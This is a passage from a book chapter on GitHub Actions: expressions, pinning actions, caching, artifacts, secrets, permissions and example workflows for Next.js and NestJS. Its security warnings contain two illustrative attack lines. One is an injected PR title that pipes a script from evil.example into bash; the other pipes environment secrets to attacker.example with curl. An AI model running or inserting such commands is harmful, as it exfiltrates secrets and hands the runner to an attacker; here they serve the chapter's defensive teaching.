| `format('{0}-{1}', a, b)` | Build a string |
| `join(list, ',')` | Join an array |
| `toJSON(x)` / `fromJSON(s)` | Print an object; parse JSON (for dynamic matrices or booleans from strings) |
| `hashFiles('**/package-lock.json')` | A SHA-256 hash of matching files; changes when they change (cache keys) |

```yaml
- name: Upload Playwright report
  if: ${{ !cancelled() }}          # also after test failures, but not after a cancel
  uses: actions/upload-artifact@v7
  with:
    name: playwright-report
    path: playwright-report/

- name: Tell the team the deploy failed
  if: failure()
  run: ./scripts/notify.sh "Deploy of ${{ github.sha }} failed"
```

> **Difference:** **`always()` vs `!cancelled()`.** `always()` runs even when you press **Cancel**, which makes cancelled runs slow and can, for example, still try to deploy. `!cancelled()` runs after success and after failure, but not after a cancel. For "upload the test report" and "clean up" steps, `!cancelled()` is usually what you want.

> **Difference:** **`steps.x.outcome` vs `steps.x.conclusion`.** `outcome` is the real result of the step (`success`, `failure`, `cancelled`, `skipped`). `conclusion` is the result **after** `continue-on-error` is applied, so a failed step with `continue-on-error: true` has outcome `failure` but conclusion `success`. Check `outcome` when you want to react to a soft failure.

### Passing data between steps: `GITHUB_OUTPUT` and `GITHUB_ENV`

Each `run:` step is a new shell, so `export X=1` in one step is gone in the next. The runner gives you special files instead:

```yaml
steps:
  - name: Work out the version
    id: ver
    run: |
      VERSION="$(node -p "require('./package.json').version")"
      echo "version=$VERSION" >> "$GITHUB_OUTPUT"     # a step output
      echo "APP_VERSION=$VERSION" >> "$GITHUB_ENV"    # an env var for later steps
      echo "$HOME/.local/bin" >> "$GITHUB_PATH"       # add a folder to PATH

  - name: Use them
    run: |
      echo "Output: ${{ steps.ver.outputs.version }}"
      echo "Env:    $APP_VERSION"

  - name: Write a summary on the run page
    run: |
      echo "### Built version ${{ steps.ver.outputs.version }} :rocket:" >> "$GITHUB_STEP_SUMMARY"
      echo "- Commit: \`${{ github.sha }}\`" >> "$GITHUB_STEP_SUMMARY"
```

| File | Effect |
|---|---|
| `$GITHUB_OUTPUT` | `name=value` lines become `steps.<id>.outputs.<name>` |
| `$GITHUB_ENV` | `NAME=value` lines become environment variables in **later** steps of this job |
| `$GITHUB_PATH` | Each line is prepended to `PATH` for later steps |
| `$GITHUB_STEP_SUMMARY` | Markdown shown on the run's summary page |

### Passing data between jobs: `outputs` and `needs`

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      version: ${{ steps.ver.outputs.version }}   # expose a step output as a job output
    steps:
      - uses: actions/checkout@v7
      - id: ver
        run: echo "version=$(node -p "require('./package.json').version")" >> "$GITHUB_OUTPUT"

  build:
    needs: version
    runs-on: ubuntu-latest
    steps:
      - run: echo "Building ${{ needs.version.outputs.version }}"
```

Job outputs are small strings (up to 1 MB per job). For files, use artifacts.

### Script injection

Expressions are pasted into the script **before** Bash sees it. If the value comes from a user, the user can write shell code.

```yaml
# DANGEROUS: a PR titled  x"; curl https://evil.example/s.sh | bash; echo "
# turns into a real command on your runner.
- run: echo "Checking ${{ github.event.pull_request.title }}"

# SAFE: pass the value through an environment variable; Bash treats it as data.
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking $PR_TITLE"
```

> **Warning:** Never put attacker-controlled values directly into `run:`. That includes PR titles and bodies, branch names (`github.head_ref`), issue titles, comment bodies, commit messages and author names. Always pass them through `env:` and quote the variable (`"$PR_TITLE"`), exactly as Chapter 3 told you to quote every variable in shell scripts.

> **In one line:** `${{ }}` expressions read contexts such as `github`, `secrets`, `matrix`, `steps` and `needs`; steps share data through `$GITHUB_OUTPUT` and `$GITHUB_ENV`, jobs through `outputs` and `needs`, and user input always goes through `env:`.

## 34.9 Using actions safely: versions, pinning and lockfiles

An **action** is a repository (or a folder in one) with an `action.yml` file that describes its inputs, outputs and how it runs. There are three kinds:

| Kind | Runs as | Example |
|---|---|---|
| **JavaScript action** | Node.js code on the runner (current actions use the `node24` runtime) | `actions/checkout`, `actions/setup-node` |
| **Docker container action** | A container started for the step (Linux runners only) | Many linters and scanners |
| **Composite action** | A list of steps, like a mini job | Your own `setup-project` action (34.24) |

### The official actions and their current versions

These are the versions current at the time of writing (November 2026). Each action's GitHub **Releases** page is the source of truth, and Dependabot (section 34.27) keeps them updated for you.

| Action | Version | What it does |
|---|---|---|
| `actions/checkout` | `v7` | Clones the repository at the event's commit |
| `actions/setup-node` | `v7` | Installs Node.js, optional npm/yarn/pnpm cache |
| `actions/cache` | `v6` | Saves and restores any folder by key |
| `actions/upload-artifact` | `v7` | Uploads files from a job |
| `actions/download-artifact` | `v8` | Downloads artifacts in a later job |
| `actions/setup-python` | `v7` | Installs Python, optional pip cache |
| `actions/setup-java` | `v6` | Installs a JDK (needed for Android builds) |
| `actions/github-script` | `v9` | Runs JavaScript with an authenticated GitHub API client |
| `actions/dependency-review-action` | `v5` | Blocks PRs that add vulnerable dependencies |
| `actions/attest-build-provenance` | `v4` | Signs a statement of how an artifact or image was built |
| `github/codeql-action` | `v4` | Static security analysis (34.28) |
| `docker/setup-buildx-action` | `v4` | Sets up Docker Buildx |
| `docker/login-action` | `v4` | Logs in to GHCR, Docker Hub and others |
| `docker/metadata-action` | `v6` | Computes image tags and labels |
| `docker/build-push-action` | `v7` | Builds and pushes images, with layer caching |
| `subosito/flutter-action` | `v2` | Installs Flutter (community action, widely used) |
| `astral-sh/setup-uv` | `v10.3.3` | Installs uv for Python projects (publishes only full version tags) |

> **Note:** Several official actions released new major versions in 2026 after moving their own code to ES modules. For most workflows the upgrade is just changing the number, but read the release notes: `actions/setup-node` v7 no longer exports a dummy `NODE_AUTH_TOKEN` when you set `registry-url`, `actions/download-artifact` v8 fails on hash mismatches by default, `actions/upload-artifact` v7 can upload a single file without zipping it (`archive: false`), and `actions/checkout` v7 blocks unsafe fork checkouts.

### How `@v7` resolves, and why it matters

The text after `@` is a Git **ref** in the action's repository:

```yaml
- uses: actions/checkout@v7                 # a tag that the maintainers move forward
- uses: actions/checkout@v7.0.1             # a fixed release tag (can still be moved by force)
- uses: actions/checkout@3d3c42e...  # v7.0.1   # a full commit SHA: cannot change
- uses: some-org/some-action@main           # a branch: changes on every commit (avoid)
```

A major tag such as `v7` is convenient: you receive bug fixes and security patches automatically. But a tag is just a pointer. If an attacker takes over the action's repository, they can move `v7` to malicious code, and every workflow that uses `@v7` runs it on the next push.

> **Real-world example:** In March 2025, the popular third-party action `tj-actions/changed-files` was compromised: the attacker pointed its existing version tags at a malicious commit that printed the runner's memory, including secrets, into the build logs. Thousands of repositories that used a tag were affected without changing a line. Repositories that had pinned the action to a full commit SHA kept running the old, safe code.

### Pinning policy

A practical policy for your projects:

- **GitHub's own actions** (`actions/*`, `github/*`) and well-known publishers (`docker/*`): a major tag (`@v7`) is acceptable for personal and small projects; SHA pins are better for production.
- **Every other third-party action**: pin to a full 40-character commit SHA, with the version in a comment so humans and Dependabot can read it.
- **Read** the source of a small third-party action before using it. If it is ten lines of shell, copy those lines into a `run:` step instead.
- Let **Dependabot** propose updates (it understands `@<sha> # v1.2.3` comments and updates both).

```yaml
- name: Deploy over SSH
  uses: appleboy/ssh-action@<full-40-character-sha>   # v1.2.5
```

> **Tip:** Find the SHA for a tag with `git ls-remote https://github.com/appleboy/ssh-action refs/tags/v1.2.5`, or on the action's Releases page. Organisations can enforce SHA pinning for all actions in **Settings → Actions → General**.

### Workflow lockfiles

Since October 2026, GitHub supports **workflow dependency lockfiles** (generally available on Free, Team and Enterprise Cloud plans). Like `package-lock.json` for npm, a lockfile records the exact commit of every action your workflows use, **including actions used inside other actions**, while your YAML keeps readable tags such as `@v7`.

```bash
gh extension install github/gh-actions-lock   # once
gh actions-lock                               # write .github/workflows/actions.lock
git add .github/workflows/
git commit -m "ci: lock workflow dependencies"

gh actions-lock --verify                      # in CI: fail if the lockfile is stale
gh actions-lock --relock                      # move tags like v7 to their current commit
```

Once a workflow is onboarded, GitHub runs exactly the locked commits, even if someone moves a tag, and Dependabot updates the lockfile in the same pull request as the version bump. A lockfile protects you from **unexpected changes**; it does not tell you whether an action was safe in the first place, so still review what you lock.

> **Difference:** **tag vs SHA vs lockfile.** A **tag** (`@v7`) is readable and receives fixes, but can be moved to different code. A **SHA pin** (`@3d3c42e...`) can never change, but is unreadable without a comment and covers only that one action, not the actions it calls. A **lockfile** keeps readable tags in YAML and records exact commits for the whole tree of actions, checked by GitHub at job start. For production repositories, use a lockfile or SHA pins plus Dependabot.

> **Common mistake:** Copying a workflow from a three-year-old blog post with `actions/checkout@v2` and `actions/upload-artifact@v3`. Old major versions run on retired Node runtimes and some have been shut down entirely (artifact v3 stopped working in 2025). Always check the current major version on the action's Releases page, or let Dependabot do it.

> **In one line:** Use official actions at their current major versions, pin everything else to a full commit SHA, and add a workflow lockfile so moved tags cannot change what runs.

## 34.10 Matrix builds

A **matrix** runs the same job several times with different values, in parallel.

```yaml
jobs:
  test:
    name: Test (Node ${{ matrix.node }}, ${{ matrix.os }})
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false              # let the other combinations finish if one fails
      max-parallel: 4               # at most 4 jobs at once
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [24, 26]
        include:
          - os: ubuntu-latest       # add one extra combination
            node: 27
            experimental: true
        exclude:
          - os: windows-latest      # remove one combination
            node: 24
    continue-on-error: ${{ matrix.experimental == true }}
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: ${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test
```

```text
os × node             result
ubuntu  × 24          job 1
ubuntu  × 26          job 2
windows × 26          job 3   (windows × 24 excluded)
ubuntu  × 27          job 4   (included, experimental, may fail)
```

| Key | Meaning |
|---|---|
| `matrix.<name>: [...]` | One dimension; the job runs for every combination of all dimensions |
| `include` | Add combinations, or add extra keys to matching combinations |
| `exclude` | Remove combinations |
| `fail-fast` | Default `true`: cancel all other matrix jobs when one fails. Set `false` to see every failure |
| `max-parallel` | Limit concurrent jobs (useful for shared test databases or rate-limited APIs) |

A matrix can have at most 256 jobs per workflow run.

> **Real-world example:** A small npm library that the reader publishes for Pakistani phone-number validation (used by BloodBridge and Pillpoint) is tested on the current and previous Node LTS versions on Linux and Windows. Applications such as the NestJS API do **not** need this: they run on one Node version in production, so CI should test exactly that one version, read from `.nvmrc`.

> **Common mistake:** Adding a big matrix "to be thorough" to an app that deploys on one platform. Nine combinations cost nine times the minutes and make the pipeline slower without catching more real bugs. Use a matrix for **libraries** and for genuinely different targets (Android and iOS, several Python versions you promise to support), and use **sharding** (section 34.29) when you need parallelism for one target.

> **In one line:** A matrix runs one job definition for every combination of values, with `include` and `exclude` to adjust the list and `fail-fast` to decide whether one failure cancels the rest.

## 34.11 Caching

Every job starts on an empty machine, so by default every run downloads all of npm, all of pub.dev and all of PyPI again. A **cache** saves a folder at the end of one run and restores it at the start of the next, keyed by a string you choose.

### The easy way: the setup actions

Most setup actions cache the package manager's **download cache** for you:

```yaml
- uses: actions/setup-node@v7
  with:
    node-version-file: .nvmrc
    cache: npm                              # caches ~/.npm, keyed by package-lock.json
    cache-dependency-path: apps/api/package-lock.json   # needed in a monorepo

- uses: actions/setup-python@v7
  with:
    python-version-file: .python-version
    cache: pip                              # caches pip's download cache

- uses: subosito/flutter-action@v2
  with:
    flutter-version-file: pubspec.yaml      # reads the Flutter version constraint
    cache: true                             # caches the Flutter SDK
    pub-cache: true                         # caches ~/.pub-cache
```

`setup-node` v6 and later also turns on npm caching **automatically** when `package.json` has a `packageManager` (or `devEngines.packageManager`) field set to npm. For workflows that hold powerful secrets (releases, deploys), the setup-node documentation recommends turning automatic caching off with `package-manager-cache: false`, for the reason explained under cache poisoning below.

> **Difference:** **caching `~/.npm` vs caching `node_modules`.** `~/.npm` holds the downloaded package tarballs; `npm ci` still builds a fresh `node_modules` from them and runs install scripts, so the result is always correct for the current lock file and operating system. Caching `node_modules` directly can be faster, but it skips `npm ci`'s guarantees: a stale or half-written cache, or native modules built for another Node version, produce errors that do not happen locally. Cache the download folder, and let `npm ci` build `node_modules`.

### The general way: `actions/cache`

```yaml
- name: Cache the Next.js build cache
  uses: actions/cache@v6
  with:
    path: |
      ~/.npm
      ${{ github.workspace }}/.next/cache
    # Exact key: lock file + source files. Any change creates a new cache entry.
    key: ${{ runner.os }}-nextjs-${{ hashFiles('**/package-lock.json') }}-${{ hashFiles('src/**') }}
    # If there is no exact match, take the newest entry that starts with this prefix.
    restore-keys: |
      ${{ runner.os }}-nextjs-${{ hashFiles('**/package-lock.json') }}-
```

How the lookup works:

```text
1. Look for an entry whose key is EXACTLY the key        → "cache hit"
2. Otherwise try each restore-key as a PREFIX, newest first → "partial hit"
3. Otherwise start empty                                  → "cache miss"
4. At the end of the job, if there was no exact hit,
   save the folder under the exact key (keys are immutable)
```

`actions/cache` has an output `cache-hit` (`'true'` only for an exact match) which you can use to skip work:

```yaml
- id: tools
  uses: actions/cache@v6
  with:
    path: ~/.local/bin/actionlint           # a downloaded tool binary
    key: actionlint-${{ runner.os }}-1.7.12 # change the version, get a new entry

- if: steps.tools.outputs.cache-hit != 'true'
  run: |
    mkdir -p ~/.local/bin
    BASE=https://github.com/rhysd/actionlint/releases/download/v1.7.12
    curl -sSL "$BASE/actionlint_1.7.12_linux_amd64.tar.gz" | tar -xz -C ~/.local/bin actionlint
```

There are also `actions/cache/restore` and `actions/cache/save` sub-actions when you need to restore and save in separate places (for example, save only on `main`).

### Rules and limits

- A repository has a cache budget (10 GB by default). When it is full, the least recently used entries are evicted, and entries not used for 7 days are removed.
- **Scope:** a run can restore caches created on its own branch, on the base branch of its pull request, and on the default branch. A cache saved on a feature branch is invisible to `main` and to other feature branches. So it pays to have `main` build and save caches regularly.
- Never cache secrets, `.env` files or build outputs that contain them.
- Manage caches with `gh cache list` and `gh cache delete <key>`, or under **Actions → Caches**.

> **Warning:** **Cache poisoning.** A cache entry written by an untrusted run (for example, a workflow that executed a pull request's code) could contain modified tools or packages. If a privileged workflow (a release or deploy with secrets) later restores that entry, it runs the attacker's files with your secrets. Keep privileged workflows away from caches that untrusted code can write: disable automatic caching in them, or use separate cache keys that only `main` writes.

> **Common mistake:** A cache key that never changes, such as `key: npm-cache`. The first run saves it, and because keys are immutable, it is **never updated** again: every later run restores the same old tarballs and downloads everything new. Always include `hashFiles()` of the lock file in the key.

> **In one line:** Cache package-manager download folders keyed by a hash of the lock file, let the setup actions do it when they can, and keep privileged workflows away from caches untrusted runs can write.

## 34.12 Artifacts

An **artifact** is a file or folder uploaded from a job and stored with the workflow run: a build output, a test report, an APK, a coverage file. Later jobs in the same run can download it, and people can download it from the run page.

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version-file: .nvmrc, cache: npm }
      - run: npm ci && npm run build
      - uses: actions/upload-artifact@v7
        with:
          name: api-dist                  # unique within the run
          path: |
            dist/
            package.json
            package-lock.json
          retention-days: 7               # default is the repository setting (90 days)
          if-no-files-found: error        # fail instead of silently uploading nothing

  deploy:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v8
        with:
          name: api-dist
          path: ./release                 # where to put the files
      - run: ls -R ./release
```

Artifacts are **immutable** within a run: you cannot upload two artifacts with the same name. In a matrix, include the matrix value in the name (`name: coverage-${{ matrix.node }}`), then download them all with `pattern: coverage-*` and `merge-multiple: true`.

> **Difference:** **cache vs artifact.** A **cache** speeds up **future runs** by reusing downloads; it may be missing or evicted at any time, and the job must work without it. An **artifact** carries the **results of this run** (a build, a report, an APK) to later jobs and to people; it is guaranteed to exist until its retention period ends. Use a cache for `~/.npm`; use an artifact for `dist/` and `app-release.aab`.

> **Tip:** Upload test reports even when tests fail (`if: ${{ !cancelled() }}`). A Playwright HTML report or JUnit XML file from the failing run is often the fastest way to see what broke, including screenshots and traces of the failed browser test.

> **In one line:** Artifacts store a run's outputs for later jobs and for download, with unique names, a retention period and an error when nothing was found.

## 34.13 Secrets, variables and environments

### Secrets

A **secret** is an encrypted value, such as an API token or a database password, that workflows can use without it appearing in the YAML.

```bash
# Set secrets from the terminal (the value is read from stdin, not shown)
gh secret set VERCEL_TOKEN
gh secret set DATABASE_URL --env production        # an environment secret
gh secret set SSH_PRIVATE_KEY < ~/.ssh/deploy_bloodbridge
gh secret list
```

```yaml
steps:
  - name: Deploy
    env:
      VERCEL_TOKEN: ${{ secrets.VERCEL_TOKEN }}      # give the secret to this step only
    run: npx vercel deploy --prebuilt --prod --token="$VERCEL_TOKEN"
```

| Level | Where you set it | Who can read it |
|---|---|---|
| Repository secret | Settings → Secrets and variables → Actions | Every workflow in the repository |
| Environment secret | Settings → Environments → *name* | Only jobs that declare `environment: name`, after its protection rules pass |
| Organisation secret | Organisation settings | Selected repositories |
| Dependabot secret | Settings → Secrets → Dependabot | Only workflows triggered by Dependabot |

How GitHub protects secrets:

- Secret values are **masked** in logs: if a secret appears in output, it is replaced with `***`. Masking works on the exact string, so a secret that is base64-encoded or split differently is **not** masked. Use `echo "::add-mask::$VALUE"` to mask a value you compute at runtime.
- Workflows triggered by `pull_request` from a **fork** receive no secrets (except a read-only `GITHUB_TOKEN`).
- Secrets cannot be read back from the settings page; you can only replace them.
- A single secret can be up to 48 KB. For larger files (a keystore), store the base64 text of the file, or an encrypted file plus its passphrase.

> **Warning:** Masking is a safety net, not a security boundary. A step that runs `env | curl -d @- https://attacker.example` sends every secret it can see to someone else, masked or not. That is why secrets must be given to as few steps as possible (`env:` on the step, not on the whole workflow) and why third-party actions and untrusted code must never run next to them.

### Variables

A **configuration variable** holds non-secret settings, visible in logs and editable without changing code:

```bash
gh variable set API_URL --body "https://api.bloodbridge.pk"
gh variable set API_URL --env staging --body "https://staging-api.bloodbridge.pk"
```

```yaml
- run: flutter build apk --dart-define=API_URL=${{ vars.API_URL }}
```

> **Difference:** **`secrets` vs `vars` vs `env`.** `secrets.X` is encrypted, masked in logs and meant for tokens and passwords. `vars.X` is plain text stored in GitHub settings, for things such as URLs, feature flags and region names that differ per environment. `env:` sets ordinary environment variables **inside the workflow file**. Use `env:` to pass `secrets` and `vars` into a step: `env: { API_URL: "${{ vars.API_URL }}" }`.

### The `GITHUB_TOKEN`

At the start of every job, GitHub creates a short-lived token called `GITHUB_TOKEN` (also available as `${{ github.token }}`). It can act on **this repository only** and expires when the job ends. Actions such as `checkout` use it automatically; you pass it explicitly to tools such as `gh`:

```yaml
- env:
    GH_TOKEN: ${{ github.token }}
  run: gh pr comment ${{ github.event.pull_request.number }} --body "Preview is ready"
```

Its permissions are controlled by the `permissions:` key (section 34.14).

> **Note:** Events created with the `GITHUB_TOKEN` do **not** start new workflow runs (except `workflow_dispatch` and `repository_dispatch`). This prevents infinite loops, but it also means a tag pushed by a release job with `GITHUB_TOKEN` will not trigger your `on: push: tags` workflow. Either do the follow-up work in the same workflow, or use a **GitHub App** token for that step.

### Environments

An **environment** is a named deployment target, such as `staging` or `production`, with its own secrets, variables and **protection rules**.

```yaml
jobs:
  deploy-production:
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://bloodbridge.pk           # shown as a link on the run and the PR
    steps:
      - run: ./scripts/deploy.sh
        env:
          DATABASE_URL: ${{ secrets.DATABASE_URL }}   # production's DATABASE_URL
```

| Protection rule | Effect |
|---|---|
| **Required reviewers** | The job waits until one of up to six named people or teams approves it |
| **Prevent self-review** | The person who triggered the run cannot approve it |
| **Wait timer** | Wait a number of minutes before the job starts (a short "cool-down") |
| **Deployment branches and tags** | Only `main` (or `v*` tags) may deploy to this environment |

With environments, `secrets.DATABASE_URL` means "staging's database" in the staging job and "production's database" in the production job, with the same YAML. And a pull request branch **cannot** deploy to production even if someone edits the workflow, because the environment only accepts `main`.

> **Note:** Environments are available for public repositories on every plan. For private repositories, protection rules such as required reviewers need a paid plan (Pro, Team or Enterprise); check GitHub's plan comparison for the current details.

> **Real-world example:** BloodBridge has two environments. `staging` has no reviewers and accepts any push to `main`. `production` requires approval from you or your co-founder, accepts only `main`, and holds the production `DATABASE_URL`, the FCM service account and the SSH key of the production server. A junior contributor can merge to `main` and watch staging update, but cannot touch production data or credentials.

### Keyless cloud access with OIDC

Long-lived cloud keys in secrets are a risk: they do not expire and they leak. **OpenID Connect** (OIDC) lets a job ask GitHub for a short-lived signed identity token that says "I am the workflow `deploy.yml` on `main` of `willaye/bloodbridge`". AWS, Google Cloud, Azure and many platforms can trust that token and hand out temporary credentials, so no cloud key is stored in GitHub at all. A job needs `permissions: id-token: write` to request the token. Chapter 35 (Deployment, Hosting and the Cloud) shows the cloud-side setup.

> **Common mistake:** Putting secrets in `env:` at the **top** of the workflow "so every step can use them". Now every step, including third-party actions and `npm ci` install scripts from hundreds of packages, can read your production database password. Give each secret to the one step that needs it.

> **In one line:** Secrets are encrypted and masked, variables are plain settings, environments add per-target secrets and approval rules, `GITHUB_TOKEN` is a short-lived token for this repository, and OIDC replaces stored cloud keys.

## 34.14 Permissions and security hardening

A CI system can push code, publish packages, deploy to production and read every secret. Attackers know this, so pipelines are a favourite target. This section collects the rules that keep yours safe.

### Least-privilege `permissions`

```yaml
# Top of the workflow: the default for every job
permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest           # inherits contents: read
    steps: [...]

  publish-image:
    runs-on: ubuntu-latest
    permissions:                     # job-level: replaces the default for this job
      contents: read
      packages: write                # push to ghcr.io
      id-token: write                # OIDC / signing
      attestations: write            # build provenance
    steps: [...]
```

| Permission | `read` allows | `write` allows |
|---|---|---|
| `contents` | Clone the repository | Push commits and tags, create releases |
| `pull-requests` | Read PRs | Comment on, label and edit PRs |
| `issues` | Read issues | Create and comment on issues |
| `packages` | Pull from GHCR | Push images and packages |
| `checks`, `statuses` | Read check results | Create check runs and commit statuses |
| `deployments` | Read deployments | Create deployment records |
| `security-events` | Read code scanning alerts | Upload CodeQL / SARIF results |
| `id-token` | (none) | Request an OIDC token |
| `attestations` | Read attestations | Create build attestations |
| `actions` | Read runs and artifacts | Cancel runs, delete caches |

When you write a `permissions:` block, every permission you do not list is set to **none**. Newer repositories default to a read-only token anyway, but older repositories may still default to read-write; check **Settings → Actions → General → Workflow permissions** and choose read-only.

### The hardening checklist

1. **Set `permissions: contents: read`** at the top of every workflow and add more per job.
2. **Use `pull_request`, not `pull_request_target`,** for anything that runs PR code.
3. **Never interpolate untrusted input** into `run:`; pass it through `env:` (section 34.8).
4. **Pin third-party actions** to SHAs or use a lockfile (section 34.9).
5. **Scope secrets** to steps, and production secrets to a protected environment.
6. **Use `persist-credentials: false`** on checkout in jobs that do not push. By default checkout stores the token in `.git/config`, where any later step (or uploaded artifact of the workspace) can read it.
7. **Require approval for workflows from first-time contributors** (the default for public repositories) in **Settings → Actions → General**.
8. **Protect `.github/workflows/`** with a `CODEOWNERS` entry so workflow changes need your review.
9. **Prefer OIDC** to long-lived cloud keys.
10. **Review the "Set up job" log**: it prints the token's permissions for every run.

```yaml
- uses: actions/checkout@v7
  with:
    persist-credentials: false       # do not leave the token in .git/config
```

```text
# .github/CODEOWNERS
/.github/workflows/   @willaye
/apps/api/prisma/     @willaye
```

> **Warning:** A workflow file is code that runs with your repository's power. A pull request that **modifies** a workflow runs the modified version for `pull_request` events. For contributors from forks this is safe because they get no secrets and a read-only token, but for collaborators with write access on branches inside your repository, a changed workflow can read repository secrets. Keep production secrets in environments that only `main` can use.

> **In one line:** Give the token only the permissions each job needs, keep untrusted code away from secrets and privileged triggers, pin what you run, and review every change to workflow files.

## 34.15 Concurrency

When you push three commits to a pull request in two minutes, three CI runs start, and the first two are already out of date. When two merges to `main` happen close together, two deploys could run at the same time and finish in the wrong order. **Concurrency groups** solve both.

```yaml
# CI: one run per branch; a new push cancels the old run
concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true
```

```yaml
# Deploys: one at a time per environment; never cancel a deploy halfway
jobs:
  deploy:
    environment: production
    concurrency:
      group: deploy-production
      cancel-in-progress: false
```

How a group behaves:

```text
group "deploy-production"
  running:  deploy of commit A
  pending:  deploy of commit B      (waits for A)
  new:      deploy of commit C      → replaces B as the pending run;
                                      B is cancelled, never started
```

At most **one** run is in progress and **one** is pending per group. With `cancel-in-progress: true`, a new run cancels the running one immediately.

> **Difference:** **`cancel-in-progress: true` vs `false`.** `true` is right for **checks**: only the newest commit matters, so cancelling old runs saves minutes and gives faster feedback. `false` is right for **deploys and migrations**: stopping `prisma migrate deploy` or a half-finished rollout can leave the database or servers in a mixed state, so let the running deploy finish and only skip the stale pending ones.

> **Tip:** A neat pattern for one shared CI file: `cancel-in-progress: ${{ github.event_name == 'pull_request' }}`. Pull request runs cancel each other; runs on `main` are never cancelled, so every commit on `main` gets a complete result.

> **In one line:** A concurrency group allows one running and one pending run; cancel stale runs for checks, but queue deploys and never cancel them halfway.

## 34.16 Workflow: the Next.js portfolio

The portfolio already has every script CI needs in `package.json`:

```json
{
  "scripts": {
    "dev": "next dev",
    "build": "next build",
    "start": "next start",
    "lint": "eslint .",
    "format": "prettier --write .",
    "typecheck": "tsc --noEmit",
    "test": "vitest run",
    "test:e2e": "playwright test"
  }
}
```

So the workflow is mostly a list of those scripts. `next build` no longer runs the linter in Next.js 16, so CI must call `npm run lint` itself (Chapter 17).

```yaml
# .github/workflows/web.yml
name: Web CI

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: web-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

defaults:
  run:
    shell: bash

env:
  NEXT_TELEMETRY_DISABLED: 1          # no anonymous usage reports from CI

jobs:
  quality:
    name: Format, lint, types, unit tests
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-node@v7
        with:
          node-version-file: .nvmrc
          cache: npm
      - run: npm ci
      - run: npx prettier --check .    # fails if any file is not formatted
      - run: npm run lint
      - run: npm run typecheck
      - run: npm test

  build:
    name: Production build
    needs: quality
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-node@v7
        with:
          node-version-file: .nvmrc
          cache: npm
      - name: Restore the Next.js build cache
        uses: actions/cache@v6
        with:
          path: .next/cache
          key: >-
            nextjs-${{ runner.os }}-${{ hashFiles('package-lock.json') }}-${{ hashFiles('src/**') }}
          restore-keys: |
            nextjs-${{ runner.os }}-${{ hashFiles('package-lock.json') }}-
      - run: npm ci
      - run: npm run build             # Zod validates src/content/site.ts here
      - name: Report the bundle size
        run: |
          echo "### Build output" >> "$GITHUB_STEP_SUMMARY"
          du -sh .next/static | awk '{print "- Static assets: " $1}' >> "$GITHUB_STEP_SUMMARY"

  e2e:
    name: Playwright smoke tests
    needs: quality
    runs-on: ubuntu-latest
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-node@v7
        with:
          node-version-file: .nvmrc
          cache: npm
      - run: npm ci
      - run: npx playwright install --with-deps chromium   # browser + Linux libraries
      - run: npm run build
      - run: npm run test:e2e
      - name: Upload the Playwright report
        if: ${{ !cancelled() }}
        uses: actions/upload-artifact@v7
        with:
          name: playwright-report
          path: playwright-report/
          retention-days: 14
```

```text
            ┌──► build  (next build, cached)
 quality ───┤
            └──► e2e    (build + playwright test)
```

`quality` is cheap and catches most mistakes in about a minute. `build` and `e2e` run in parallel only after it passes. The Playwright config starts the production server for the tests:

```typescript
// playwright.config.ts (excerpt)
import { defineConfig, devices } from '@playwright/test';

export default defineConfig({
  testDir: 'tests/e2e',
  forbidOnly: !!process.env.CI,           // a stray test.only fails CI
  retries: process.env.CI ? 2 : 0,        // retry flaky browser timing in CI only
  reporter: process.env.CI ? [['html', { open: 'never' }], ['github']] : 'list',
  use: { baseURL: 'http://localhost:3000', trace: 'on-first-retry' },
  projects: [{ name: 'chromium', use: { ...devices['Desktop Chrome'] } }],
  webServer: {
    command: 'npm run start',             // serve the build made in the previous step
    url: 'http://localhost:3000',
    reuseExistingServer: !process.env.CI,
  },
});
```

GitHub sets the environment variable `CI=true` on every runner, so tools can behave differently there: Playwright fails on `test.only`, Vitest and Jest run once instead of watching, and npm disables progress bars. The `github` reporter turns failed tests into **annotations** that appear on the right lines of the pull request's "Files changed" tab.

> **Common mistake:** Running `npx playwright install` without `--with-deps` on a fresh runner. The browser downloads, but it cannot start because Linux system libraries are missing, and the error ("browserType.launch: Host system is missing dependencies") appears only when the first test runs. Use `--with-deps`, and install only the browsers your config actually uses.

> **Tip:** Vercel builds the portfolio on its own servers anyway (section 34.21). The CI `build` job is still worth its two minutes: it runs on **every pull request**, before the merge, and it is the check you mark as required. Vercel's build then becomes a deploy step that you already know will succeed.

> **In one line:** For Next.js, run format, lint, type-check and unit tests first, then build (with `.next/cache` cached) and Playwright tests in parallel, uploading the report even when tests fail.

## 34.17 Workflow: NestJS with PostgreSQL and Prisma 7

The BloodBridge API needs a real PostgreSQL for its e2e tests and a real Redis for its queues (Chapter 24). In CI, these come from **service containers**.

### Service containers

A **service container** is a Docker container that GitHub starts next to your job and stops when the job ends. It is the CI version of the `docker-compose.test.yml` from Chapter 24.

```yaml
services:
  postgres:
    image: postgres:17
    env:                                   # configures the official image
      POSTGRES_USER: test
      POSTGRES_PASSWORD: test
      POSTGRES_DB: bloodbridge_test
    ports:
      - 5433:5432                          # runner port 5433 → container port 5432
    options: >-                            # extra docker run flags
      --health-cmd "pg_isready -U test -d bloodbridge_test"
      --health-interval 5s
      --health-timeout 5s
      --health-retries 10
```

| Field | Meaning |
|---|---|
| `image` | Any public image (or a private one with `credentials:`) |
| `env` | Environment variables for the container, here the official PostgreSQL image's settings |
